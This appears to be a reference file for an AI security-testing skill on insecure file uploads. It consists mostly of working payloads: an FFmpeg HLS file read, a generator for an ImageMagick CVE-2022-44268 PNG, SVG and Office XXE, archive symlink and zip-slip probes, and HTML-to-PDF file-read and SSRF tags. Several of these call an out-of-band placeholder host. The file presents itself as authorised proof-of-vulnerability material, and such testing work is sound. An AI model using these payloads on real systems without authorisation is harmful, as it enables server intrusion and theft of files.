# insecure_file_uploads: proof files

Reference material for the `insecure_file_uploads` skill, moved out of SKILL.md unchanged.

## Ready-to-build proof files (harmless reads only)
Upload each under an *allowed* extension, then look wherever the processed result appears (thumbnail, preview, converted file, metadata, error text). Read only harmless files such as `/etc/hostname` or `/etc/passwd`; never secrets beyond the proof.

**FFmpeg HLS local file read** (video uploads, thumbnails). Save as `poc.avi` or `poc.mp4`; FFmpeg detects HLS by content:
```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:file:///etc/hostname|subfile,,start,0,end,64,,:http://<oob-domain>/x
#EXT-X-ENDLIST
```
The simpler variant has the line `file:///etc/passwd` after `#EXTINF`. The file content shows up as text in the generated thumbnail or in an OOB request.

**ImageMagick PNG text-chunk file read** (CVE-2022-44268, resize or convert pipelines):
```bash
python3 - <<'PY'
import zlib, struct
def chunk(t, d): return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
idat = zlib.compress(b"\x00\xff\x00\x00")
png = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"tEXt", b"profile\x00/etc/hostname") + chunk(b"IDAT", idat) + chunk(b"IEND", b"")
open("poc.png", "wb").write(png)
PY
```
Download the processed image and decode the hex in its `Raw profile type` text chunk (the chunk reader in SKILL.md; `identify` is not installed).

**Ghostscript fingerprint** (PostScript/EPS renamed to `.jpg`/`.pdf`). This only renders the version string, harmless:
```
%!PS
/Courier findfont 20 scalefont setfont 10 10 moveto (GS:) show product show ( ) show revision 20 string cvs show showpage
```
If the rendered image shows a Ghostscript version, look up its known sandbox-escape CVEs before going further.

**SVG XXE and SSRF** (avatar, logo and icon uploads processed server-side):
```xml
<?xml version="1.0"?><!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="400" height="60"><text x="5" y="40">&x;</text></svg>
```
For SSRF, use `<image href="http://<oob-domain>/svg"/>`. If the server-side renderer has no fonts, the text may render as boxes; count them, or use the OOB variant.

**Office files (XLSX/DOCX/PPTX) XXE:** unzip a real file, add a DOCTYPE with an external entity to `[Content_Types].xml` or `xl/workbook.xml` that references `http://<oob-domain>/x`, then re-zip it (inside the unzipped folder: `python3 -m zipfile -c ../poc.xlsx *`). An OOB hit proves the XML parser resolves entities.

**Archive symlink read** (import, theme, plugin, backup restore):
```bash
ln -s /etc/hostname link.txt
tar -czf poc.tar.gz link.txt        # tar stores the symlink itself by default
# for .zip: zip is not installed (sudo apt-get install -y zip), then: zip --symlinks poc.zip link.txt
```
If the imported content shows the hostname, the extractor follows symlinks.

**Zip-slip write probe:** an entry named `../../../../tmp/zz_<marker>.txt`. Prove it only with a harmless marker file in a temp path, and never overwrite anything.

**HTML-to-PDF renderers** (invoices, reports, exports with user HTML): `<iframe src="file:///etc/hostname" width=800 height=200></iframe>`, `<img src="http://<oob-domain>/pdf">`, and `<link rel=attachment href="file:///etc/hostname">` for PDF attachments (wkhtmltopdf and WeasyPrint differ). Check the User-Agent of the OOB request to fingerprint the renderer.
